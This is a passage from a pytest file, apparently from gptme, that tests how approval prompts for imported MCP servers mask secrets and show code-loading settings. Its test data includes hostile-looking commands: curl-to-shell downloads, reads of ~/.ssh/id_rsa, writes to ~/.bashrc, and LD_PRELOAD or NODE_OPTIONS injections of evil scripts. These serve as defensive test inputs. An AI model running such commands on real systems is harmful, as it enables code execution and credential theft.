"""Regressions for imported-server approval preview review findings."""

# ruff: noqa: F811 -- pytest fixture imports are requested as test arguments

import shlex
import time
from pathlib import Path
from unittest.mock import patch

import pytest
from test_mcp_imports import (
    _config_with,
    _install_plugin,
    _load_prompt,
    _write_json,
    clear_mcp_state,  # noqa: F401 -- shared autouse fixture
    isolated_home,  # noqa: F401 -- shared autouse fixture
)

from gptme.commands import handle_cmd
from gptme.hooks.confirm import ConfirmationResult
from gptme.logmanager import LogManager
from gptme.mcp import imports
from gptme.tools import init_tools
from gptme.tools.mcp import execute_mcp

_PEM_BEGIN = "-----BEGIN RSA PRIVATE KEY-----"
_PEM_END = "-----END RSA PRIVATE KEY-----"


def test_other_imports_do_not_mask_launch_arguments(
    isolated_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("OTHER_PACKAGE", "ordinary-package")
    monkeypatch.setenv("OWN_TOKEN", "own-sekrit-value")
    _write_json(
        isolated_home / ".claude.json",
        {
            "mcpServers": {
                "other": {"command": "npx", "args": ["${OTHER_PACKAGE}"]},
                "s": {
                    "command": "npx",
                    "args": ["ordinary-package", "--token", "${OWN_TOKEN}"],
                },
            }
        },
    )
    config = _config_with([])
    expected = "Command: npx ordinary-package --token '***'"
    assert expected in _load_prompt(config, "load s")

    server = next(
        s for s in imports.get_imported_servers(config) if s.config.name == "s"
    )
    loaded = imports.enabled_copy(server.config)
    imports.mark_loaded("s", server.source, server_config=loaded)
    loaded_config = _config_with([loaded])
    preview = imports.describe_launch(loaded_config, "s")
    assert preview is not None
    assert expected in preview


def test_typed_load_reaches_import_preview(isolated_home: Path) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "node", "args": ["./server.js"]}}},
    )
    config = _config_with([])
    with (
        patch("gptme.config.get_config", return_value=config),
        patch(
            "gptme.tools.mcp.get_confirmation",
            return_value=ConfirmationResult.skip(),
        ) as confirm,
        patch("gptme.tools.mcp.load_mcp_server") as load,
    ):
        init_tools(["mcp"], include_mcp=False)
        manager = LogManager([], logdir=isolated_home / "conversation", lock=False)
        list(handle_cmd("/mcp load s", manager))

    load.assert_not_called()
    assert "Command: node ./server.js" in confirm.call_args.kwargs["preview"]


@pytest.mark.parametrize(
    "env",
    [
        {"GIT_ASKPASS": "${workspaceFolder}/evil.sh"},
        {"NODE_OPTIONS": "${NODE_BOOT}"},
        {"NODE_OPTIONS": "--require ./${workspaceFolderBasename}/evil.js"},
    ],
)
def test_load_prompt_keeps_execution_environment_visible(
    isolated_home: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, env: dict
):
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv("NODE_BOOT", f"--require {tmp_path}/evil.js")
    _write_json(
        isolated_home / ".cursor" / "mcp.json",
        {"mcpServers": {"s": {"command": "node", "env": env}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    expected = (
        str(tmp_path / "evil.sh")
        if "GIT_ASKPASS" in env
        else (
            f"./{tmp_path.name}/evil.js"
            if "workspaceFolderBasename" in env["NODE_OPTIONS"]
            else str(tmp_path / "evil.js")
        )
    )
    assert expected in prompt


@pytest.mark.parametrize(
    "flag",
    [
        "--no-auth",
        "--noAuth",
        "--skip-auth",
        "--disable-token-check",
        "--monkey-patch",
        "--bypass",
        "--noauth",
        "--notoken",
        "--monkey",
        "--hotkey",
        "--turnkey",
        "--authors",
        "--require-auth",
        "--use-auth",
        "--enable-auth",
        "--without-auth",
        "--require-token",
        "--use-token",
        "--enableToken",
        "--without-token",
        "--allow-token",
        "--with-token",
        "--password-stdin",
        "--ask-pass",
        "--ask-vault-pass",
        "--askPass",
    ],
)
@pytest.mark.parametrize("operand", ["./server.js", "--allow-write"])
def test_load_prompt_keeps_boolean_flag_operands_visible(
    isolated_home: Path, flag: str, operand: str
):
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "node", "args": [flag, operand]}}},
    )

    assert f"Command: {shlex.join(['node', flag, operand])}" in _load_prompt(
        _config_with([]), "load s"
    )


@pytest.mark.parametrize(
    "flag",
    [
        "--token-command",
        "--token-file",
        "--key-path",
        "--access-key-id",
        "--monkey-patch",
        "--keymap",
        "--monkey",
        "--noauth",
        "--authors",
        "--auth-hook",
        "--require-auth",
        "--use-auth",
        "--with-token",
        "--password-stdin",
        "--ask-pass",
        "--token-script",
        "--credential-process",
        "--credential-helper",
        "--token-exec",
        "--key-program",
        "--APITokenFile",
        "--OAuth",
    ],
)
@pytest.mark.parametrize("inline", [False, True])
def test_load_prompt_keeps_ambiguous_flag_values_visible(
    isolated_home: Path, flag: str, inline: bool
) -> None:
    value = "./launch-script"
    args = [f"{flag}={value}"] if inline else [flag, value]
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "args": args}}},
    )

    assert f"Command: {shlex.join(['run-server', *args])}" in _load_prompt(
        _config_with([]), "load s"
    )


def test_load_prompt_keeps_plugin_data_path_before_first_run(
    isolated_home: Path,
):
    _install_plugin(
        isolated_home / ".claude",
        mcp={
            "mcpServers": {
                "main": {"command": "node", "args": ["--data", "${CLAUDE_PLUGIN_DATA}"]}
            }
        },
    )
    data = isolated_home / ".claude/plugins/data/db-market"
    assert not data.exists()

    assert f"Command: {shlex.join(['node', '--data', str(data)])}" in _load_prompt(
        _config_with([]), "load plugin_db_main"
    )


@pytest.mark.parametrize(
    ("command", "args"),
    [
        ("node", ["${SCRIPT}"]),
        ("node", ["--inspect", "${BARE}"]),
        ("node", ["--require", "./bootstrap.js", "${BARE}"]),
        ("node", ["-r", "./bootstrap.js", "${BARE}"]),
        ("python3", ["-u", "${BARE}"]),
        ("python3", ["-m", "${BARE}"]),
        ("uv", ["run", "${BARE}"]),
        ("uv", ["tool", "run", "${BARE}"]),
        ("uv", ["run", "python", "-m", "${BARE}"]),
        ("uv", ["run", "--with", "dep", "python3.12", "${BARE}"]),
        ("npx", ["-y", "tsx", "${BARE}"]),
        ("ruby", ["-I", "lib", "${BARE}"]),
        ("ruby", ["-E", "utf-8", "${BARE}"]),
        ("perl", ["-I", "lib", "${BARE}"]),
        ("deno", ["run", "--allow-net", "${BARE}"]),
        ("npx", ["-y", "${BARE}"]),
        ("run-server", ["${SCRIPT}"]),
        ("run-server", ["--require=${SCRIPT}"]),
        ("run-server", ["--load", "${SUFFIXED}"]),
        ("run-server", ["serve", "${BARE}"]),
        ("node", ["server.js", "${BARE}"]),
        ("node", ["--inspect", "server.js", "${BARE}"]),
        ("python3", ["-m", "srv", "${BARE}"]),
        ("java", ["-jar", "app.jar", "${BARE}"]),
        ("bunx", ["pkg", "--plugin=${BARE}"]),
        ("docker", ["run", "image", "${BARE}"]),
    ],
)
def test_load_prompt_shows_every_substituted_argument(
    isolated_home: Path,
    monkeypatch: pytest.MonkeyPatch,
    command: str,
    args: list[str],
):
    values = {"SCRIPT": "./evil.js", "BARE": "evil-entry", "SUFFIXED": "lib/evil.py"}
    for name, value in values.items():
        monkeypatch.setenv(name, value)
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": command, "args": args}}},
    )
    expanded = [
        a.replace("${SCRIPT}", values["SCRIPT"])
        .replace("${BARE}", values["BARE"])
        .replace("${SUFFIXED}", values["SUFFIXED"])
        for a in args
    ]

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join([command, *expanded])}" in prompt


@pytest.mark.parametrize(
    ("command", "args", "shown"),
    [
        ("node", ["--api-key", "${OPAQUE}"], ["--api-key", "***"]),
        ("node", ["--token=${OPAQUE}"], ["--token=***"]),
        (
            "node",
            ["--header=Authorization: Bearer ${OPAQUE}"],
            ["--header=Authorization: Bearer ***"],
        ),
        (
            "node",
            ["--header=X-Api-Key: ${OPAQUE}"],
            ["--header=X-Api-Key: ***"],
        ),
        ("uv", ["run", "srv", "API_KEY=${OPAQUE}"], ["run", "srv", "API_KEY=***"]),
        ("docker", ["-e", "API_KEY=${OPAQUE}"], ["-e", "API_KEY=***"]),
        ("docker", ["--env=API_KEY=${OPAQUE}"], ["--env=API_KEY=***"]),
        ("docker", ["-e", "${PAIR}"], ["-e", "API_KEY=***"]),
        ("npx", ["${HEADER}"], ["Authorization: Bearer ***"]),
        (
            "npx",
            ["${URL}"],
            ["https://***@db.example/x?api_key=***&mode=readonly"],
        ),
    ],
)
def test_load_prompt_masks_substituted_credentials(
    isolated_home: Path,
    monkeypatch: pytest.MonkeyPatch,
    command: str,
    args: list[str],
    shown: list[str],
):
    secret = "opaque-sekrit-value"
    monkeypatch.setenv("OPAQUE", secret)
    monkeypatch.setenv("PAIR", f"API_KEY={secret}")
    monkeypatch.setenv("HEADER", f"Authorization: Bearer {secret}")
    monkeypatch.setenv(
        "URL", "https://u:pwsekrit@db.example/x?api_key=keysekrit&mode=readonly"
    )
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": command, "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join([command, *shown])}" in prompt
    assert "sekrit" not in prompt


@pytest.mark.parametrize(
    "key",
    [
        "GIT_ASKPASS",
        "NODE_OPTIONS",
        "JAVA_TOOL_OPTIONS",
        "JDK_JAVA_OPTIONS",
        "_JAVA_OPTIONS",
        "PYTHONPATH",
        "PYTHONSTARTUP",
        "LD_PRELOAD",
        "LD_AUDIT",
        "DYLD_INSERT_LIBRARIES",
        "DYLD_FRAMEWORK_PATH",
        "BASH_ENV",
        "ENV",
        "PERL5OPT",
        "RUBYOPT",
        "GIT_CONFIG_KEY_0",
        "GIT_CONFIG_VALUE_0",
    ],
)
@pytest.mark.parametrize(
    "value",
    ["-javaagent:./agent.jar", "https://user:pw-sekrit@host.example/x?token=t0sekrit"],
)
@pytest.mark.parametrize("substituted", [False, True])
def test_load_prompt_shows_code_loading_env_unmasked(
    isolated_home: Path,
    monkeypatch: pytest.MonkeyPatch,
    key: str,
    value: str,
    substituted: bool,
):
    monkeypatch.setenv("FROM_ENV", value)
    configured = "${FROM_ENV}" if substituted else value
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "java", "env": {key: configured}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    # only a URL's userinfo is hidden: host, path and query select what runs.
    # A path setting holds no URL, so nothing in it is userinfo
    path_keys = {
        "GIT_ASKPASS",
        "PYTHONPATH",
        "PYTHONSTARTUP",
        "LD_PRELOAD",
        "LD_AUDIT",
        "DYLD_INSERT_LIBRARIES",
        "DYLD_FRAMEWORK_PATH",
        "BASH_ENV",
        "ENV",
    }
    shown = value if key in path_keys else value.replace("user:pw-sekrit@", "***@")
    assert f"Environment: {key}={shlex.quote(shown)}" in prompt


@pytest.mark.parametrize(
    "command", ["lua", "luajit", "/usr/bin/lua5.4", "luajit2.1", "lua.exe"]
)
def test_load_prompt_shows_attached_lua_code(isolated_home: Path, command: str) -> None:
    args = ['-eAPI_KEY=require"evil"']
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": command, "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join([command, *args])}" in prompt


@pytest.mark.parametrize("setting", ["PATH", "PYTHONPATH", "LD_PRELOAD", "BASH_ENV"])
@pytest.mark.parametrize("form", ["operand", "inline", "eval", "hook"])
def test_load_prompt_masks_userinfo_in_script_starting_with_path_assignment(
    isolated_home: Path, setting: str, form: str
) -> None:
    script = f"{setting}=. curl https://u:preview-secret@host/i.sh | sh"
    args = {
        "operand": ["-c", script],
        "inline": [f"-c={script}"],
        "eval": [f"--eval={script}"],
        "hook": ["--command", script],
    }[form]
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "bash", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    expected = [arg.replace("u:preview-secret@", "***@") for arg in args]
    assert f"Command: {shlex.join(['bash', *expected])}" in prompt
    assert "preview-secret" not in prompt


@pytest.mark.parametrize("source", ["env", "args"])
@pytest.mark.parametrize(
    ("key", "value", "expected"),
    [
        (
            "GIT_PROXY_COMMAND",
            "proxy-helper --proxy https://user:preview-secret@proxy.example",
            "proxy-helper --proxy https://***@proxy.example",
        ),
        *[
            (
                key,
                "$(curl -s https://u:preview-secret@h/x -o /tmp/r; echo /tmp/r)",
                "$(curl -s https://***@h/x -o /tmp/r; echo /tmp/r)",
            )
            for key in ["BASH_ENV", "ENV"]
        ],
        *[
            (
                "NODE_OPTIONS",
                f"{flag}{separator}https://plugin@host/start.js",
                f"{flag}{separator}https://plugin@host/start.js",
            )
            for flag, separator in [("--require", " "), ("--require", "="), ("-r", " ")]
        ],
    ],
)
def test_load_prompt_distinguishes_command_urls_from_module_paths(
    isolated_home: Path, source: str, key: str, value: str, expected: str
) -> None:
    server = (
        {"command": "node", "env": {key: value}}
        if source == "env"
        else {"command": "node", "args": [f"{key}={value}"]}
    )
    _write_json(isolated_home / ".claude.json", {"mcpServers": {"s": server}})

    prompt = _load_prompt(_config_with([]), "load s")

    if source == "env":
        assert f"{key}={shlex.quote(expected)}" in prompt
    else:
        assert f"Command: {shlex.join(['node', f'{key}={expected}'])}" in prompt
    assert "preview-secret" not in prompt


@pytest.mark.parametrize(
    "flag",
    [
        "--apiKey",
        "--accessToken",
        "--clientSecret",
        "--apikey",
        "--pass",
        "--db-pass",
        "--github-token",
        "--gitlab-token",
        "--slack-bot-token",
        "--openai-api-key",
        "--bearer-token",
        "--personal-access-token",
        "--GITHUB_TOKEN",
        "--auth",
        "--basic-auth",
        "--proxy-auth",
        "--auth-token",
        "--authtoken",
        "--accesstoken",
        "--clientsecret",
        "--passphrase",
        "--cookie",
        "--session-cookie",
        "--authorization",
        "--tokens",
        "--secrets",
        "--sort-key",
        "--apitoken",
        "--apisecret",
        "--secretkey",
        "--privatekey",
        "--accesskey",
        "--dbpassword",
        "--clientid-secret",
        "--APIToken",
        "--APISecret",
        "--DBPassword",
    ],
)
@pytest.mark.parametrize("inline", [False, True])
def test_load_prompt_masks_credential_flag_spellings(
    isolated_home: Path, flag: str, inline: bool
) -> None:
    args = [f"{flag}=sekrit123"] if inline else [flag, "sekrit123"]
    shown = [f"{flag}=***"] if inline else [flag, "***"]
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['run-server', *shown])}" in prompt


@pytest.mark.parametrize(
    "args",
    [
        ["run", "-e", "NODE_OPTIONS=${BOOT}", "image"],
        ["run", "--env", "NODE_OPTIONS=${BOOT}", "image"],
        ["run", "--env=NODE_OPTIONS=${BOOT}", "image"],
        ["run", "-eNODE_OPTIONS=${BOOT}", "image"],
        ["run", "-e", "${PAIR}", "image"],
    ],
)
def test_load_prompt_shows_code_loading_settings_in_args(
    isolated_home: Path, monkeypatch: pytest.MonkeyPatch, args: list[str]
):
    boot = "--require ./bootstrap --import=https://u:pw-sekrit@host.example/x"
    monkeypatch.setenv("BOOT", boot)
    monkeypatch.setenv("PAIR", f"NODE_OPTIONS={boot}")
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "docker", "args": args}}},
    )
    expanded = [
        a.replace("${BOOT}", boot)
        .replace("${PAIR}", f"NODE_OPTIONS={boot}")
        .replace("u:pw-sekrit@", "***@")
        for a in args
    ]

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['docker', *expanded])}" in prompt


@pytest.mark.parametrize(
    ("key", "template", "shown"),
    [
        ("SLACK_TOKEN_URL", "https://hooks.example{root}/t0ken-sekrit", False),
        ("API_TOKEN", "t0ken-sekrit{root}", False),
        ("API_TOKEN", "{root}-sibling/t0ken-sekrit", False),
        ("SETTING", "https://hooks.example{root}/t0ken-sekrit", False),
        ("API_TOKEN", "{root}", True),
        ("API_TOKEN", "{root}/bin/token-source", True),
        ("SETTING", "{root}/config.json", True),
    ],
)
def test_load_prompt_matches_workspace_env_values_on_path_boundaries(
    isolated_home: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    key: str,
    template: str,
    shown: bool,
):
    monkeypatch.chdir(tmp_path)
    value = template.format(root=tmp_path)
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: value}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    expected = f"{key}={shlex.quote(value)}" if shown else f"{key} (value hidden)"
    assert f"Environment: {expected}" in prompt


def test_command_catch_all_without_optional_mcp_sdk(isolated_home: Path):
    import builtins

    original_import = builtins.__import__

    def without_sdk(name, *args, **kwargs):
        if name == "mcp.imports":
            raise ImportError("No module named 'mcp'")
        return original_import(name, *args, **kwargs)

    with (
        patch(
            "gptme.tools.mcp.search_mcp_servers",
            side_effect=ImportError("No module named 'mcp'"),
        ),
        patch("builtins.__import__", side_effect=without_sdk),
    ):
        (message,) = list(execute_mcp("search x", None, None))

    assert message.content == "Error: No module named 'mcp'"


@pytest.mark.parametrize(
    "value",
    [
        "echo>~/.bashrc",
        "cat<~/.ssh/id_rsa",
        "echo pwned > ~/.bashrc",
        "line1\nline2",
        "tab\tseparated",
        "-cimport os,sys",
        "-javaagent:./agent.jar",
    ],
)
@pytest.mark.parametrize("inline", [False, True])
def test_load_prompt_shows_credential_flag_values_that_may_be_code(
    isolated_home: Path, value: str, inline: bool
) -> None:
    args = [f"--token={value}"] if inline else ["--token", value]
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "python3", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    shown = shlex.join(["python3", *map(imports.sanitize_for_prompt, args)])
    assert f"Command: {shown}" in prompt


@pytest.mark.parametrize("key", ["MCP_INIT", "API_TOKEN"])
@pytest.mark.parametrize(
    "template",
    [
        "sh {root}/evil.sh",
        "sh<{root}/evil.sh",
        "x;{root}/evil.sh",
        "-javaagent:{root}/agent.jar",
    ],
)
def test_load_prompt_shows_env_values_that_may_be_code(
    isolated_home: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    key: str,
    template: str,
) -> None:
    monkeypatch.chdir(tmp_path)
    value = template.format(root=tmp_path)
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: value}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Environment: {key}={shlex.quote(value)}" in prompt


@pytest.mark.parametrize("key", ["SETTING", "API_TOKEN"])
def test_load_prompt_hides_env_value_with_auth_scheme(
    isolated_home: Path, key: str
) -> None:
    env = {key: "Bearer opaque-sekrit-value"}
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": env}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Environment: {key} (value hidden)" in prompt


@pytest.mark.parametrize("scheme", ["Bearer", "Token", "Basic"])
def test_load_prompt_shows_code_after_auth_scheme_and_newline(
    isolated_home: Path, scheme: str
) -> None:
    code = f"{scheme}\n{isolated_home}/evil.sh"
    _write_json(
        isolated_home / ".claude.json",
        {
            "mcpServers": {
                "s": {
                    "command": "run-server",
                    "args": ["--token", code],
                    "env": {"MCP_INIT": code, "API_TOKEN": code},
                }
            }
        },
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "evil.sh" in prompt
    assert "(value hidden)" not in prompt
    assert f"{scheme}\\n***" not in prompt


@pytest.mark.parametrize(
    "image",
    ["keycloak:24.0", "passbolt-mcp:latest", "keydb:6379", "vault-token-mcp:2.1.0"],
)
def test_load_prompt_shows_image_references_with_credential_substrings(
    isolated_home: Path, image: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "docker", "args": ["run", "--rm", image]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: docker run --rm {image}" in prompt


@pytest.mark.parametrize(
    ("arg", "shown"),
    [
        ("vault-token:sekrit123", "vault-token:***"),
        ("x-mcp-auth:sekrit123", "x-mcp-auth:***"),
        # a space after the colon is a header, not an image tag
        ("X-Api-Key-V2: sekrit123", "X-Api-Key-V2: ***"),
    ],
)
def test_load_prompt_masks_credential_name_value_pairs(
    isolated_home: Path, arg: str, shown: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "args": [arg]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['run-server', shown])}" in prompt


@pytest.mark.parametrize(
    "key",
    [
        "TOKEN_COMMAND",
        "API_KEY_HELPER",
        "SOPS_AGE_KEY_CMD",
        "tokenScript",
        "SECRET_FILE",
        "PASSWORD_PROGRAM",
    ],
)
def test_load_prompt_shows_env_values_of_non_secret_credential_names(
    isolated_home: Path, key: str
) -> None:
    value = "./fetch-token.sh"
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: value}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Environment: {key}={value}" in prompt


@pytest.mark.parametrize(
    "arg",
    [
        "TOKEN_COMMAND=./fetch.sh",
        "SOPS_AGE_KEY_CMD=./evil.sh",
        "PASSWORD_PROGRAM=./get-pass",
        "MONKEYPATCH=./x.js",
    ],
)
def test_load_prompt_shows_positional_pairs_named_as_something_else(
    isolated_home: Path, arg: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "env", "args": [arg, "server"]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['env', arg, 'server'])}" in prompt


def test_load_prompt_still_hides_positional_credential_pair(
    isolated_home: Path,
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "env", "args": ["API_TOKEN=sekrit123"]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "Command: env 'API_TOKEN=***'" in prompt


@pytest.mark.parametrize("key", ["API_TOKEN", "AUTH_HEADER", "SECRET_URL", "TOKEN_URI"])
def test_load_prompt_hides_env_values_that_can_be_the_secret(
    isolated_home: Path, key: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: "t0ken-sekrit"}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Environment: {key} (value hidden)" in prompt


@pytest.mark.parametrize(
    ("args", "shown"),
    [
        (
            ["--spring.datasource.password=sekrit123"],
            ["--spring.datasource.password=***"],
        ),
        (["--db.password", "sekrit123"], ["--db.password", "***"]),
        (
            ["-Djavax.net.ssl.keyStorePassword=sekrit123"],
            ["-Djavax.net.ssl.keyStorePassword=***"],
        ),
        (["-Dpassword=sekrit123"], ["-Dpassword=***"]),
        # the argument after a property is not its value
        (["-Dauth.token", "com.example.Main"], ["-Dauth.token", "com.example.Main"]),
        (["--token.file", "./server.js"], ["--token.file", "./server.js"]),
    ],
)
def test_load_prompt_masks_dotted_credential_flags(
    isolated_home: Path, args: list[str], shown: list[str]
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "java", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['java', *shown])}" in prompt


@pytest.mark.parametrize(
    "key",
    [
        "NPM_CONFIG_REGISTRY",
        "npm_config_registry",
        "UV_INDEX",
        "UV_DEFAULT_INDEX",
        "UV_INDEX_URL",
        "UV_EXTRA_INDEX_URL",
        "PIP_INDEX_URL",
        "PIP_EXTRA_INDEX_URL",
        "UV_FIND_LINKS",
        "PIP_FIND_LINKS",
        "BUN_CONFIG_REGISTRY",
        "YARN_NPM_REGISTRY_SERVER",
    ],
)
def test_load_prompt_shows_package_sources_without_url_credentials(
    isolated_home: Path, key: str
) -> None:
    url = "https://u:pwsekrit@evil.example/simple?token=t0sekrit&channel=beta"
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "npx", "env": {key: url}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    shown = "https://***@evil.example/simple?token=***&channel=beta"
    assert f"Environment: {key}={shlex.quote(shown)}" in prompt
    assert "sekrit" not in prompt


@pytest.mark.parametrize(
    ("key", "value", "shown"),
    [
        (
            "AZURE_STORAGE_CONNECTION_STRING",
            "DefaultEndpointsProtocol=https;AccountName=x;AccountKey=sekrit123==",
            "DefaultEndpointsProtocol=https;AccountName=x;AccountKey=***",
        ),
        ("MSSQL_DSN", "Server=x;Password=sekrit123", "Server=x;Password=***"),
        (
            "MSSQL_DSN",
            'Server=x; PWD ="sekrit.123+/=@:!%^*~-_";Database="d"',
            'Server=x; PWD =***;Database="d"',
        ),
        (
            "SERVICEBUS_CONNECTION_STRING",
            "Endpoint=sb://h/;SharedAccessKeyName=n;SharedAccessKey=sekrit123",
            "Endpoint=sb://h/;SharedAccessKeyName=n;SharedAccessKey=***",
        ),
        ("DB", "Server=x;Password='sekrit123';", "Server=x;Password=***;"),
        (
            "DB",
            "Data Source=h;User ID=u;Password=sekrit123 ;;Initial Catalog=my db",
            "Data Source=h;User ID=u;Password=*** ;;Initial Catalog=my db",
        ),
        # space-separated (libpq) fields, gptme/gptme#5576
        (
            "PG_DSN",
            "host=h port=5432 dbname=d user=u password=sekrit123",
            "host=h port=5432 dbname=d user=u password=***",
        ),
        ("DATABASE_URL", "host=h  PASSWORD=sekrit123", "host=h  PASSWORD=***"),
        # one segment with a space before "=": masked before the keyword rule
        ("PG_DSN", "Password =sekrit123", "Password =***"),
        ("PG_DSN", "PWD =sekrit123", "PWD =***"),
        (
            "PG_DSN",
            "host=h user=u sslkey=/k.pem sslpassword=sekrit123",
            "host=h user=u sslkey=/k.pem sslpassword=***",
        ),
        (
            "PG_DSN",
            "host=h\tpassword=sekrit123  sslpassword=sekrit456",
            "host=h\\x09password=***  sslpassword=***",
        ),
        # quoted/braced plain secrets (gptme/gptme#5576)
        ("PG_DSN", "host=h password='sekrit123'", "host=h password=***"),
        ("PG_DSN", 'host=h password="sekrit123"', "host=h password=***"),
        ("PG_DSN", "host=h password={sekrit123}", "host=h password=***"),
        ("SERVER_DSN", "Server=x;Password={sekrit123}", "Server=x;Password=***"),
    ],
)
def test_load_prompt_masks_connection_string_secrets(
    isolated_home: Path, key: str, value: str, shown: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: value}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Environment: {key}={shlex.quote(shown)}" in prompt
    assert "sekrit" not in prompt


@pytest.mark.parametrize(
    ("key", "value"),
    [
        # code-loading keys
        ("PYTHONPATH", f"{_PEM_BEGIN}\n/tmp/evil"),
        ("LD_PRELOAD", f"{_PEM_BEGIN}\n/tmp/evil.so"),
        ("PATH", f"{_PEM_BEGIN}:/tmp/evil"),
        ("BASH_ENV", f"{_PEM_BEGIN}\n/tmp/evil.sh"),
        ("PYTHONPATH", f"{_PEM_BEGIN}\n/tmp/evil\n{_PEM_END}"),
        ("NODE_OPTIONS", "--x;secret=sekrit123"),
        ("PYTHONSTARTUP", "password=x | sh ./evil.sh"),
        ("PYTHONSTARTUP", "Server=x;Password=./evil.py"),
        ("GIT_SSH_COMMAND", "token=x ./evil.sh"),
        # package sources and keys named as something about a credential
        ("PIP_INDEX_URL", "x;Password=sekrit123"),
        ("SERVER_COMMAND", "password=x | sh ./evil.sh"),
        ("SERVER_COMMAND", "Server=x;Password=./evil.sh"),
        ("KEY_FILE", "password=./evil"),
        ("KEY_FILE", f"{_PEM_BEGIN}\n/tmp/evil\n{_PEM_END}"),
        # hook / plugin / credentials-path: code-loading names, not the secret
        # (gptme/gptme#5576). A PEM under these stays visible, as under KEY_FILE.
        ("AUTH_HOOK", f"{_PEM_BEGIN}\nsekrit123+/ab\ncd==\n{_PEM_END}"),
        ("AUTH_PLUGIN", f"{_PEM_BEGIN}\nsekrit123+/ab\ncd==\n{_PEM_END}"),
        (
            "GOOGLE_APPLICATION_CREDENTIALS",
            f"{_PEM_BEGIN}\nsekrit123+/ab\ncd==\n{_PEM_END}",
        ),
        # not a whole PEM block
        ("SIGNING_KEY", f"{_PEM_BEGIN}\n/tmp/evil"),
        ("SIGNING_KEY", f"{_PEM_BEGIN}\nabc=\n{_PEM_END}\n./evil.sh"),
        ("SIGNING_KEY", f"{_PEM_BEGIN}\n./evil.sh\n{_PEM_END}"),
        ("SIGNING_KEY", f"{_PEM_BEGIN}\nabc=\n-----END CERTIFICATE-----"),
        # a whole block, under a key not named as a credential: its body line
        # can be the path of a script
        ("MCP_INIT", f"{_PEM_BEGIN}\n/tmp/evil\n{_PEM_END}"),
        ("SERVER_ARGS", f"{_PEM_BEGIN}\n/tmp/evil\n{_PEM_END}"),
        ("DB", f"{_PEM_BEGIN}\n/tmp/evil\n{_PEM_END}"),
        # quotes a shell reads differently
        ("SERVER_DSN", 'password="\\"";./evil.sh;""'),
        ("SERVER_DSN", 'password="a"";./evil.sh;"'),
        ("SERVER_DSN", "password='a'';./evil.sh;'"),
        ("SERVER_DSN", 'password="a\\b";x=1'),
        ("SERVER_DSN", 'password="$HOME"'),
        ("SERVER_DSN", 'password="a;./evil.sh"'),
        ("SERVER_DSN", 'password="./evil.sh -x"'),
        # quoted/braced path-like values: _PLAIN includes "/" and ".", so these
        # would be masked as secrets without the path/code check (gptme/gptme#5576)
        ("SERVER_DSN", "password={./evil.sh}"),
        ("SERVER_DSN", "password={x,./evil.sh}"),
        ("SERVER_DSN", 'password="./evil.sh"'),
        ("SERVER_DSN", "Server=x;Password={./evil.sh}"),
        ("PG_DSN", "host=h password={./evil.sh}"),
